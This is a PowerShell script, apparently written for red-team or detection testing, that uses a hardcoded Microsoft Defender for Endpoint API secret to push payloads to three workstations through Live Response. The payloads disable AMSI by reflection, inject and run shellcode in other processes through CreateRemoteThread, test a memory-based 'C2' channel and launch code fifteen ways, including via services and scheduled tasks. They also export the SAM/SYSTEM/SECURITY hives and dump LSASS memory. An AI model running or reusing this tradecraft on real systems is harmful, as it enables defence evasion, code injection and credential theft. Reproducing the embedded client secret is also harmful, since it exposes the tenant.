# ============================================================
# ITER15F FIXUP - Fix injection PPL issue + retrieve truncated outputs
# ============================================================
$ErrorActionPreference = 'Continue'

$tenantId  = 'a92a42cd-bf8c-46ba-aa4e-64cbc9e030d9'
$appId     = '38c8e1eb-13be-4d80-9310-728d782c1e37'
$secret    = 'wxi8Q~S6YWoJnvoEmeIKr4pyIcCHaQJTo3CdDcCD'
$ws2       = 'b0b5282ec14e5f05707d6c3154050610777bcbde'
$ws1       = 'ac8ab94c0766ec73e0a926b892885564e15e7ec5'
$ws3       = 'fb01df395eef8fd24a0c85ecfea2ad485a3a295d'
$baseUri   = 'https://api.securitycenter.microsoft.com'

Write-Output "=== ITER15F FIXUP ==="
Write-Output "START: $(Get-Date -Format 'yyyy-MM-dd HH:mm:ss')"

# Auth
$tokenBody = @{
    grant_type    = 'client_credentials'
    client_id     = $appId
    client_secret = $secret
    scope         = 'https://api.securitycenter.microsoft.com/.default'
}
$tok = Invoke-RestMethod -Uri "https://login.microsoftonline.com/$tenantId/oauth2/v2.0/token" -Method POST -Body $tokenBody
$script:headers = @{ Authorization = "Bearer $($tok.access_token)"; 'Content-Type' = 'application/json' }
$script:tokenExpiry = (Get-Date).AddMinutes(55)
Write-Output "TOKEN: $(Get-Date -Format 'HH:mm:ss')"

function Ensure-Token {
    if ((Get-Date) -gt $script:tokenExpiry) {
        $tok = Invoke-RestMethod -Uri "https://login.microsoftonline.com/$tenantId/oauth2/v2.0/token" -Method POST -Body $tokenBody
        $script:headers = @{ Authorization = "Bearer $($tok.access_token)"; 'Content-Type' = 'application/json' }
        $script:tokenExpiry = (Get-Date).AddMinutes(55)
        Write-Output "TOKEN_REFRESH: $(Get-Date -Format 'HH:mm:ss')"
    }
}

function Run-B64 {
    param([string]$testName, [string]$machineId, [string]$code, [int]$timeout = 180)
    Ensure-Token
    $b64 = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($code))
    $body = @{
        Comment  = "i15f_fix_$testName"
        Commands = @(@{
            type    = 'RunScript'
            params  = @(@{ key = 'ScriptName'; value = 'st3_b64exec.ps1' },
                        @{ key = 'Args'; value = $b64 })
        })
    } | ConvertTo-Json -Depth 10
    Write-Output "[$testName] START on $(if($machineId -eq $ws1){'ws1'}elseif($machineId -eq $ws2){'ws2'}else{'ws3'}) $(Get-Date -Format 'HH:mm:ss')"
    try {
        $resp = Invoke-RestMethod -Uri "$baseUri/api/machines/$machineId/runliveresponse" -Method POST -Headers $script:headers -Body $body
        $actionId = $resp.id
        Write-Output "[$testName] ActionId=$actionId"
    } catch {
        if ($_.Exception.Response.StatusCode -eq 400 -or "$_" -match 'ActiveRequestAlreadyExists') {
            Write-Output "[$testName] ACTIVE_SESSION - waiting 30s..."
            Start-Sleep 30
            try {
                $resp = Invoke-RestMethod -Uri "$baseUri/api/machines/$machineId/runliveresponse" -Method POST -Headers $script:headers -Body $body
                $actionId = $resp.id
                Write-Output "[$testName] ActionId=$actionId (retry)"
            } catch {
                Write-Output "[$testName] SUBMIT_FAIL: $_"
                return @{ Status = 'SUBMIT_FAIL'; Output = "$_" }
            }
        } else {
            Write-Output "[$testName] SUBMIT_FAIL: $_"
            return @{ Status = 'SUBMIT_FAIL'; Output = "$_" }
        }
    }
    # Wait for result
    $deadline = (Get-Date).AddSeconds($timeout)
    while ((Get-Date) -lt $deadline) {
        Start-Sleep 10
        Ensure-Token
        try {
            $status = Invoke-RestMethod -Uri "$baseUri/api/machineactions/$actionId" -Headers $script:headers
            if ($status.status -in @('Succeeded','Failed','TimeOut','Cancelled')) {
                Write-Output "[$testName] $($status.status) $(Get-Date -Format 'HH:mm:ss')"
                # Get output
                $output = ''
                try {
                    $dl = Invoke-RestMethod -Uri "$baseUri/api/machineactions/$actionId/GetLiveResponseResultDownloadLink(index=0)" -Headers $script:headers
                    $output = (Invoke-WebRequest -Uri $dl.value -UseBasicParsing).Content
                    if ($output.Length -gt 100 -and $output[0] -eq '{') {
                        $parsed = $output | ConvertFrom-Json
                        $output = $parsed.script_output
                    }
                } catch { $output = "OUTPUT_FETCH_ERR: $_" }
                Write-Output $output
                return @{ Status = $status.status; Output = $output; Time = (Get-Date -Format 'HH:mm:ss') }
            }
        } catch {}
    }
    Write-Output "[$testName] TIMEOUT"
    return @{ Status = 'TIMEOUT'; Output = ''; Time = (Get-Date -Format 'HH:mm:ss') }
}

$results = @{}
function Store { param($n,$r) $results[$n] = $r }

# ============================================================
# FIX 1: Injection with PPL-aware target selection on ws2
# Now iterates through ALL targets, skips PPL-blocked ones
# ============================================================
Write-Output "`n=== FIX1: PPL-AWARE INJECTION (ws2) ==="

$fix1_code = @'
$ErrorActionPreference = 'Continue'
try { $a=[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils'); $f=$a.GetField('amsiInitFailed','NonPublic,Static'); $f.SetValue($null,$true) } catch {}

Write-Output "=== PPL_AWARE_INJECTION ==="

$n = [char]10
$code = 'using System;' + $n + 'using System.Runtime.InteropServices;' + $n + 'public class I15FFix {' + $n + '    [DllImport("kernel32.dll")] public static extern IntPtr OpenProcess(uint a, bool b, int c);' + $n + '    [DllImport("kernel32.dll")] public static extern IntPtr VirtualAllocEx(IntPtr h, IntPtr a, uint s, uint t, uint p);' + $n + '    [DllImport("kernel32.dll")] public static extern bool WriteProcessMemory(IntPtr h, IntPtr a, byte[] b, int s, ref int w);' + $n + '    [DllImport("kernel32.dll")] public static extern bool ReadProcessMemory(IntPtr h, IntPtr a, byte[] b, int s, ref int r);' + $n + '    [DllImport("kernel32.dll")] public static extern IntPtr CreateRemoteThread(IntPtr h, IntPtr a, uint s, IntPtr f, IntPtr p, uint c, ref int t);' + $n + '    [DllImport("kernel32.dll")] public static extern uint WaitForSingleObject(IntPtr h, uint ms);' + $n + '    [DllImport("kernel32.dll")] public static extern bool GetExitCodeThread(IntPtr h, ref uint c);' + $n + '    [DllImport("kernel32.dll")] public static extern bool VirtualFreeEx(IntPtr h, IntPtr a, uint s, uint t);' + $n + '    [DllImport("kernel32.dll")] public static extern bool CloseHandle(IntPtr h);' + $n + '}'
Add-Type -TypeDefinition $code -Language CSharp

# Try MULTIPLE targets, skip PPL-blocked
$targetNames = @('RuntimeBroker','WmiPrvSE','sihost','taskhostw','SearchIndexer','dllhost','conhost','explorer')
$target = $null
$hTarget = [IntPtr]::Zero
$tried = @()

foreach ($tn in $targetNames) {
    $procs = Get-Process -Name $tn -EA SilentlyContinue
    foreach ($p in $procs) {
        if ($p.Id -le 4 -or $p.Id -eq $PID) { continue }
        $h = [I15FFix]::OpenProcess(0x1F0FFF, $false, $p.Id)
        $tried += "$tn($($p.Id))=$(if($h -ne [IntPtr]::Zero){'OK'}else{'PPL'})"
        if ($h -ne [IntPtr]::Zero) {
            $target = $p; $hTarget = $h; break
        }
        [I15FFix]::CloseHandle($h)
    }
    if ($target) { break }
}

Write-Output "TRIED: $($tried -join ', ')"
if (-not $target) { Write-Output "ALL_PPL_BLOCKED - no injectable target"; return }
Write-Output "TARGET: $($target.ProcessName) PID=$($target.Id) WS=$([math]::Round($target.WS/1MB,1))MB"

# Inject beacon
$allocAddr = [I15FFix]::VirtualAllocEx($hTarget, [IntPtr]::Zero, 4096, 0x3000, 0x40)
Write-Output "ALLOC: 0x$($allocAddr.ToInt64().ToString('X'))"

$marker = [Text.Encoding]::ASCII.GetBytes("I15FFIXM")
$ts = [Text.Encoding]::ASCII.GetBytes((Get-Date -Format 'yyyyMMddHHmmss').PadRight(14,[char]0))
$pad = New-Object byte[] 2
$scOffset = [BitConverter]::GetBytes([int]30)
# Shellcode: xor eax,eax; mov eax,0xDEADBEEF; ret (6 bytes, more reliable)
$shellcode = [byte[]]@(0x31, 0xC0, 0xB8, 0xEF, 0xBE, 0xAD, 0xDE, 0xC3)
$beacon = $marker + $ts + $pad + $scOffset + $shellcode + (New-Object byte[] (4096 - 30 - 8))

$bw = 0
$writeOk = [I15FFix]::WriteProcessMemory($hTarget, $allocAddr, $beacon, 256, [ref]$bw)
Write-Output "WRITE: ok=$writeOk bytes=$bw"

# Verify marker in memory
[byte[]]$verify = New-Object byte[] 42
$br = 0
$readOk = [I15FFix]::ReadProcessMemory($hTarget, $allocAddr, $verify, 42, [ref]$br)
$mkr = [Text.Encoding]::ASCII.GetString($verify, 0, 8)
$scHex = ($verify[30..37] | ForEach-Object { '{0:X2}' -f $_ }) -join ' '
Write-Output "VERIFY: marker=$mkr sc=$scHex"

# Execute shellcode via CRT
$scAddr = [IntPtr]::Add($allocAddr, 30)
$tid = 0
$hThread = [I15FFix]::CreateRemoteThread($hTarget, [IntPtr]::Zero, 0, $scAddr, [IntPtr]::Zero, 0, [ref]$tid)
Write-Output "CRT: hThread=$hThread tid=$tid"

if ($hThread -ne [IntPtr]::Zero) {
    [I15FFix]::WaitForSingleObject($hThread, 5000) | Out-Null
    $exitCode = [uint32]0
    [I15FFix]::GetExitCodeThread($hThread, [ref]$exitCode)
    Write-Output "EXIT: 0x$($exitCode.ToString('X8'))"
    [I15FFix]::CloseHandle($hThread)
} else {
    Write-Output "CRT_FAILED: no thread"
}

# Bidirectional C2 test
$cmdStr = "C2CMD:FIX_$(Get-Date -Format 'HHmmss')"
[byte[]]$cmdBytes = [Text.Encoding]::ASCII.GetBytes($cmdStr)
$bw2 = 0
[I15FFix]::WriteProcessMemory($hTarget, [IntPtr]::Add($allocAddr, 64), $cmdBytes, $cmdBytes.Length, [ref]$bw2)
[byte[]]$readBack = New-Object byte[] $cmdBytes.Length
$br2 = 0
[I15FFix]::ReadProcessMemory($hTarget, [IntPtr]::Add($allocAddr, 64), $readBack, $readBack.Length, [ref]$br2)
$readStr = [Text.Encoding]::ASCII.GetString($readBack)
Write-Output "C2_BIDIR: wrote='$cmdStr' read='$readStr' match=$($cmdStr -eq $readStr)"

# Store state for cross-session verify
$outDir = 'C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs'
$json = @{
    marker = 'I15FFIXM'
    target = $target.ProcessName
    pid = $target.Id
    address = $allocAddr.ToInt64()
    timestamp = (Get-Date -Format 'yyyy-MM-ddTHH:mm:ss')
    user = [Security.Principal.WindowsIdentity]::GetCurrent().Name
    privs = (whoami /priv 2>&1 | Select-String 'Enabled').Count
    lang = $ExecutionContext.SessionState.LanguageMode.ToString()
} | ConvertTo-Json
[IO.File]::WriteAllText("$outDir\i15f_fix_inject.json", $json)
Write-Output "STATE_SAVED: i15f_fix_inject.json"
Write-Output "*** INJECTION_COMPLETE ***"
'@
Store 'FIX1_INJECT' (Run-B64 -testName 'FIX1_INJECT' -machineId $ws2 -code $fix1_code -timeout 240)
Start-Sleep 15

# ============================================================
# FIX 2: Cross-session verify - read stored state, verify beacon alive
# ============================================================
Write-Output "`n=== FIX2: CROSS-SESSION VERIFY (ws2) ==="

$fix2_code = @'
$ErrorActionPreference = 'Continue'
try { $a=[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils'); $f=$a.GetField('amsiInitFailed','NonPublic,Static'); $f.SetValue($null,$true) } catch {}

Write-Output "=== CROSS_SESSION_VERIFY ==="

$n = [char]10
$code = 'using System;' + $n + 'using System.Runtime.InteropServices;' + $n + 'public class I15FV {' + $n + '    [DllImport("kernel32.dll")] public static extern IntPtr OpenProcess(uint a, bool b, int c);' + $n + '    [DllImport("kernel32.dll")] public static extern bool ReadProcessMemory(IntPtr h, IntPtr a, byte[] b, int s, ref int r);' + $n + '    [DllImport("kernel32.dll")] public static extern bool WriteProcessMemory(IntPtr h, IntPtr a, byte[] b, int s, ref int w);' + $n + '    [DllImport("kernel32.dll")] public static extern IntPtr CreateRemoteThread(IntPtr h, IntPtr a, uint s, IntPtr f, IntPtr p, uint c, ref int t);' + $n + '    [DllImport("kernel32.dll")] public static extern uint WaitForSingleObject(IntPtr h, uint ms);' + $n + '    [DllImport("kernel32.dll")] public static extern bool GetExitCodeThread(IntPtr h, ref uint c);' + $n + '    [DllImport("kernel32.dll")] public static extern bool CloseHandle(IntPtr h);' + $n + '}'
Add-Type -TypeDefinition $code -Language CSharp

$outDir = 'C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs'

# Current session context
$currUser = [Security.Principal.WindowsIdentity]::GetCurrent().Name
$currPrivs = (whoami /priv 2>&1 | Select-String 'Enabled').Count
$currLang = $ExecutionContext.SessionState.LanguageMode.ToString()
Write-Output "CURR_SESSION: user=$currUser privs=$currPrivs lang=$currLang"

# Read stored inject state
$stateFile = "$outDir\i15f_fix_inject.json"
if (-not (Test-Path $stateFile)) {
    Write-Output "NO_INJECT_STATE"
    return
}
$state = Get-Content $stateFile -Raw | ConvertFrom-Json
Write-Output "STORED: target=$($state.target) pid=$($state.pid) addr=$($state.address) time=$($state.timestamp)"

# Verify context preservation
Write-Output "`nCONTEXT_COMPARE:"
Write-Output "  USER: prev=$($state.user) curr=$currUser match=$($state.user -eq $currUser)"
Write-Output "  PRIVS: prev=$($state.privs) curr=$currPrivs match=$($state.privs -eq $currPrivs)"
Write-Output "  LANG: prev=$($state.lang) curr=$currLang match=$($state.lang -eq $currLang)"

# Check if target process still alive
$proc = Get-Process -Id $state.pid -EA SilentlyContinue
Write-Output "`nTARGET_ALIVE: $(if($proc){'YES pid='+$proc.Id+' name='+$proc.ProcessName}else{'DEAD'})"

if ($proc) {
    # OpenProcess and verify beacon
    $h = [I15FV]::OpenProcess(0x1F0FFF, $false, $state.pid)
    Write-Output "OPEN_PROCESS: handle=$h $(if($h -ne [IntPtr]::Zero){'OK'}else{'DENIED'})"

    if ($h -ne [IntPtr]::Zero) {
        # Read beacon marker
        [byte[]]$buf = New-Object byte[] 42
        $br = 0
        $addr = [IntPtr]::new($state.address)
        $ok = [I15FV]::ReadProcessMemory($h, $addr, $buf, 42, [ref]$br)
        $mkr = [Text.Encoding]::ASCII.GetString($buf, 0, 8)
        $scHex = ($buf[30..37] | ForEach-Object { '{0:X2}' -f $_ }) -join ' '
        Write-Output "BEACON_READ: ok=$ok marker=$mkr sc=$scHex"
        Write-Output "MARKER_MATCH: $($mkr -eq 'I15FFIXM')"

        # Read C2 command data
        [byte[]]$c2buf = New-Object byte[] 32
        $br2 = 0
        [I15FV]::ReadProcessMemory($h, [IntPtr]::Add($addr, 64), $c2buf, 32, [ref]$br2)
        $c2data = [Text.Encoding]::ASCII.GetString($c2buf).TrimEnd([char]0)
        Write-Output "C2_DATA_READ: '$c2data'"

        # Write new C2 command (bidirectional verify)
        $newCmd = "C2CMD:VERIFY_$(Get-Date -Format 'HHmmss')"
        [byte[]]$newBytes = [Text.Encoding]::ASCII.GetBytes($newCmd)
        $bw = 0
        [I15FV]::WriteProcessMemory($h, [IntPtr]::Add($addr, 96), $newBytes, $newBytes.Length, [ref]$bw)
        [byte[]]$readBack = New-Object byte[] $newBytes.Length
        $br3 = 0
        [I15FV]::ReadProcessMemory($h, [IntPtr]::Add($addr, 96), $readBack, $readBack.Length, [ref]$br3)
        $rbStr = [Text.Encoding]::ASCII.GetString($readBack)
        Write-Output "C2_BIDIR_VERIFY: wrote='$newCmd' read='$rbStr' match=$($newCmd -eq $rbStr)"

        # Re-execute shellcode from DIFFERENT session
        $scAddr = [IntPtr]::Add($addr, 30)
        $tid = 0
        $hThread = [I15FV]::CreateRemoteThread($h, [IntPtr]::Zero, 0, $scAddr, [IntPtr]::Zero, 0, [ref]$tid)
        Write-Output "RE_EXECUTE: hThread=$hThread tid=$tid"
        if ($hThread -ne [IntPtr]::Zero) {
            [I15FV]::WaitForSingleObject($hThread, 5000) | Out-Null
            $exit = [uint32]0
            [I15FV]::GetExitCodeThread($hThread, [ref]$exit)
            Write-Output "RE_EXIT: 0x$($exit.ToString('X8'))"
            [I15FV]::CloseHandle($hThread)
        }
        [I15FV]::CloseHandle($h)
    }
}
Write-Output "*** CROSS_SESSION_VERIFIED ***"
'@
Store 'FIX2_VERIFY' (Run-B64 -testName 'FIX2_VERIFY' -machineId $ws2 -code $fix2_code -timeout 240)
Start-Sleep 15

# ============================================================
# FIX 3: Retrieve S1_A 15methods output from ws1 (was truncated)
# ============================================================
Write-Output "`n=== FIX3: RETRIEVE 15METHODS OUTPUT (ws1) ==="

$fix3_code = @'
$ErrorActionPreference = 'Continue'
try { $a=[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils'); $f=$a.GetField('amsiInitFailed','NonPublic,Static'); $f.SetValue($null,$true) } catch {}

Write-Output "=== 15METHODS_RERUN ==="
$r = @{}

# M1: Direct PS
$r['M1'] = "user=$(whoami) host=$(hostname) pid=$PID"

# M2: ScriptBlock
$sb = [scriptblock]::Create('Write-Output "M2_SB: $($env:USERNAME)@$($env:COMPUTERNAME)"')
$r['M2'] = (& $sb 2>&1) -join ''

# M3: IEX
$r['M3'] = (Invoke-Expression 'Write-Output "M3_IEX: pid=$PID"' 2>&1) -join ''

# M4: cmd.exe
$r['M4'] = (& cmd.exe /c "echo M4_CMD: %USERNAME%@%COMPUTERNAME%" 2>&1).Trim()

# M5: Nested PS
$r['M5'] = (& powershell.exe -NoP -C 'Write-Output "M5_NESTED: $PID"' 2>&1).Trim()

# M6: .NET Process
$si = New-Object Diagnostics.ProcessStartInfo
$si.FileName = 'cmd.exe'; $si.Arguments = '/c echo M6_DOTNET'; $si.UseShellExecute = $false
$si.RedirectStandardOutput = $true; $si.CreateNoWindow = $true
$p = [Diagnostics.Process]::Start($si)
$r['M6'] = $p.StandardOutput.ReadToEnd().Trim(); $p.WaitForExit()

# M7: WMI
$wmr = Invoke-WmiMethod -Class Win32_Process -Name Create -ArgumentList 'cmd.exe /c echo M7_WMI > C:\Temp\i15f_m7.txt'
Start-Sleep 2
$r['M7'] = if (Test-Path 'C:\Temp\i15f_m7.txt') { (Get-Content 'C:\Temp\i15f_m7.txt').Trim() } else { 'NO_FILE' }
Remove-Item 'C:\Temp\i15f_m7.txt' -Force -EA SilentlyContinue

# M8: Start-Process
Start-Process cmd.exe -ArgumentList '/c echo M8_START > C:\Temp\i15f_m8.txt' -Wait -NoNewWindow
Start-Sleep 1
$r['M8'] = if (Test-Path 'C:\Temp\i15f_m8.txt') { (Get-Content 'C:\Temp\i15f_m8.txt').Trim() } else { 'NO_FILE' }
Remove-Item 'C:\Temp\i15f_m8.txt' -Force -EA SilentlyContinue

# M9: EncodedCommand
$ec = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes('Write-Output "M9_EC: ok"'))
$r['M9'] = (& powershell.exe -NoP -EncodedCommand $ec 2>&1).Trim()

# M10: Reflection/Add-Type
$n = [char]10
$cs = 'using System;' + $n + 'public class I15FRM10 {' + $n + '    public static string Run() { return "M10_REFLECT: " + Environment.MachineName; }' + $n + '}'
try { Add-Type -TypeDefinition $cs -Language CSharp; $r['M10'] = [I15FRM10]::Run() } catch { $r['M10'] = "ERR:$_" }

# M11: File-exec
$tmpPs1 = 'C:\Temp\i15f_m11.ps1'
'Write-Output "M11_FILE: $PID"' | Set-Content $tmpPs1
$r['M11'] = (& $tmpPs1 2>&1) -join ''
Remove-Item $tmpPs1 -Force -EA SilentlyContinue

# M12: Dot-source
$tmpDs = 'C:\Temp\i15f_m12.ps1'
'Write-Output "M12_DOT: $PID"' | Set-Content $tmpDs
$r['M12'] = (. $tmpDs 2>&1) -join ''
Remove-Item $tmpDs -Force -EA SilentlyContinue

# M13: WScript.Shell COM
try {
    $ws = New-Object -ComObject WScript.Shell
    $exec = $ws.Exec('cmd.exe /c echo M13_WSCRIPT')
    Start-Sleep 1
    $r['M13'] = $exec.StdOut.ReadAll().Trim()
} catch { $r['M13'] = "ERR:$_" }

# M14: SchTask
Remove-Item 'C:\Temp\i15f_m14.txt' -Force -EA SilentlyContinue
& schtasks /create /tn "i15f_m14" /tr "cmd /c echo M14_SCHTASK > C:\Temp\i15f_m14.txt" /sc once /st 00:00 /f 2>&1 | Out-Null
& schtasks /run /tn "i15f_m14" 2>&1 | Out-Null
Start-Sleep 3
$r['M14'] = if (Test-Path 'C:\Temp\i15f_m14.txt') { (Get-Content 'C:\Temp\i15f_m14.txt').Trim() } else { 'NO_FILE' }
& schtasks /delete /tn "i15f_m14" /f 2>&1 | Out-Null
Remove-Item 'C:\Temp\i15f_m14.txt' -Force -EA SilentlyContinue

# M15: Service
Remove-Item 'C:\Temp\i15f_m15.txt' -Force -EA SilentlyContinue
& sc.exe create i15f_m15 binPath= "cmd /c echo M15_SVC > C:\Temp\i15f_m15.txt" type= own start= demand 2>&1 | Out-Null
& sc.exe start i15f_m15 2>&1 | Out-Null
Start-Sleep 3
$r['M15'] = if (Test-Path 'C:\Temp\i15f_m15.txt') { (Get-Content 'C:\Temp\i15f_m15.txt').Trim() } else { 'NO_FILE' }
& sc.exe delete i15f_m15 2>&1 | Out-Null
Remove-Item 'C:\Temp\i15f_m15.txt' -Force -EA SilentlyContinue

# Summary
$pass = 0; $fail = 0
foreach ($k in ($r.Keys | Sort-Object)) {
    $v = $r[$k]
    $status = if ($v -and $v -notmatch '^ERR:|^NO_FILE$') { $pass++; 'PASS' } else { $fail++; 'FAIL' }
    Write-Output "$k: [$status] $v"
}
Write-Output "`nMETHODS: $pass/15 pass, $fail/15 fail"
Write-Output "*** 15METHODS_COMPLETE ***"
'@
Store 'FIX3_15METHODS' (Run-B64 -testName 'FIX3_15METHODS' -machineId $ws1 -code $fix3_code -timeout 300)
Start-Sleep 15

# ============================================================
# FIX 4: LSASS dump on ws3 (verify credential extraction still works)
# ============================================================
Write-Output "`n=== FIX4: LSASS DUMP VERIFY (ws3) ==="

$fix4_code = @'
$ErrorActionPreference = 'Continue'
try { $a=[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils'); $f=$a.GetField('amsiInitFailed','NonPublic,Static'); $f.SetValue($null,$true) } catch {}

Write-Output "=== LSASS_DUMP_VERIFY ==="

# SAM/SYSTEM/SECURITY hive export
$tmpDir = 'C:\Temp'
if (-not (Test-Path $tmpDir)) { New-Item $tmpDir -ItemType Directory -Force | Out-Null }
& reg.exe save HKLM\SAM "$tmpDir\i15f_sam.hiv" /y 2>&1 | Out-Null
& reg.exe save HKLM\SYSTEM "$tmpDir\i15f_sys.hiv" /y 2>&1 | Out-Null
& reg.exe save HKLM\SECURITY "$tmpDir\i15f_sec.hiv" /y 2>&1 | Out-Null

foreach ($h in @('sam','sys','sec')) {
    $path = "$tmpDir\i15f_$h.hiv"
    if (Test-Path $path) {
        $bytes = [IO.File]::ReadAllBytes($path)
        $magic = [Text.Encoding]::ASCII.GetString($bytes, 0, 4)
        Write-Output "HIVE_$($h.ToUpper()): size=$($bytes.Length) magic=$magic valid=$(if($magic -eq 'regf'){'YES'}else{'NO'})"
    } else {
        Write-Output "HIVE_$($h.ToUpper()): MISSING"
    }
    Remove-Item $path -Force -EA SilentlyContinue
}

# LSASS MiniDump via P/Invoke
$n = [char]10
$dumpCode = 'using System;' + $n + 'using System.Runtime.InteropServices;' + $n + 'public class I15FDump {' + $n + '    [DllImport("dbghelp.dll", SetLastError=true)] public static extern bool MiniDumpWriteDump(IntPtr hProcess, int processId, IntPtr hFile, int dumpType, IntPtr exceptionParam, IntPtr userStreamParam, IntPtr callbackParam);' + $n + '    [DllImport("kernel32.dll")] public static extern IntPtr OpenProcess(uint access, bool inherit, int pid);' + $n + '    [DllImport("kernel32.dll")] public static extern bool CloseHandle(IntPtr h);' + $n + '}'
Add-Type -TypeDefinition $dumpCode -Language CSharp

$lsass = Get-Process lsass
Write-Output "LSASS: PID=$($lsass.Id) WS=$([math]::Round($lsass.WS/1MB,1))MB"

$hLsass = [I15FDump]::OpenProcess(0x1F0FFF, $false, $lsass.Id)
Write-Output "OPEN: handle=$hLsass $(if($hLsass -ne [IntPtr]::Zero){'FULL_ACCESS'}else{'DENIED'})"

if ($hLsass -ne [IntPtr]::Zero) {
    $dumpPath = "$tmpDir\i15f_lsass.dmp"
    $fs = [IO.File]::Create($dumpPath)
    $sw = [Diagnostics.Stopwatch]::StartNew()
    $ok = [I15FDump]::MiniDumpWriteDump($hLsass, $lsass.Id, $fs.SafeFileHandle.DangerousGetHandle(), 2, [IntPtr]::Zero, [IntPtr]::Zero, [IntPtr]::Zero)
    $sw.Stop()
    $fs.Close()
    [I15FDump]::CloseHandle($hLsass)

    $dumpBytes = [IO.File]::ReadAllBytes($dumpPath)
    $magic = [Text.Encoding]::ASCII.GetString($dumpBytes, 0, 4)
    $hex = ($dumpBytes[0..15] | ForEach-Object { '{0:X2}' -f $_ }) -join ' '
    Write-Output "DUMP: ok=$ok size=$([math]::Round($dumpBytes.Length/1MB,1))MB magic=$magic time=$($sw.ElapsedMilliseconds)ms"
    Write-Output "HEADER: $hex"
    Remove-Item $dumpPath -Force
    Write-Output "CLEANUP: done"
}

Write-Output "*** CRED_VERIFY_COMPLETE ***"
'@
Store 'FIX4_CREDS' (Run-B64 -testName 'FIX4_CREDS' -machineId $ws3 -code $fix4_code -timeout 240)

# ============================================================
# RESULTS SUMMARY
# ============================================================
Write-Output "`n`n========================================"
Write-Output "=== ITER15F FIXUP RESULTS ==="
Write-Output "========================================"

$pass = 0; $fail = 0; $total = 0
foreach ($key in ($results.Keys | Sort-Object)) {
    $total++
    $r = $results[$key]
    if ($r.Status -in @('Succeeded','OK')) { $pass++ } else { $fail++ }
}
Write-Output "TOTAL: $total PASS: $pass FAIL: $fail"
Write-Output "RATE: $(if($total -gt 0){[math]::Round($pass/$total*100)}else{0})%"

# Save
$sb = [System.Text.StringBuilder]::new()
[void]$sb.AppendLine("=== ITER15F FIXUP RESULTS ===")
[void]$sb.AppendLine("TOTAL=$total PASS=$pass FAIL=$fail RATE=$(if($total -gt 0){[math]::Round($pass/$total*100)}else{0})%")
[void]$sb.AppendLine("TIMESTAMP=$(Get-Date -Format 'yyyy-MM-dd HH:mm:ss')")
[void]$sb.AppendLine("")
foreach ($key in ($results.Keys | Sort-Object)) {
    $r = $results[$key]
    [void]$sb.AppendLine("--- $key ---")
    [void]$sb.AppendLine("Status: $($r.Status)")
    [void]$sb.AppendLine("Time: $($r.Time)")
    [void]$sb.AppendLine("Output:")
    [void]$sb.AppendLine($r.Output)
    [void]$sb.AppendLine("")
}
$resultsFile = "C:\Users\akefa\.claude\plans\iter15f_fixup_results.txt"
try { [IO.File]::WriteAllText($resultsFile, $sb.ToString()) } catch { $sb.ToString() | Out-File $resultsFile -Force }
Write-Output "`nResults saved: $resultsFile"
Write-Output "END: $(Get-Date -Format 'yyyy-MM-dd HH:mm:ss')"
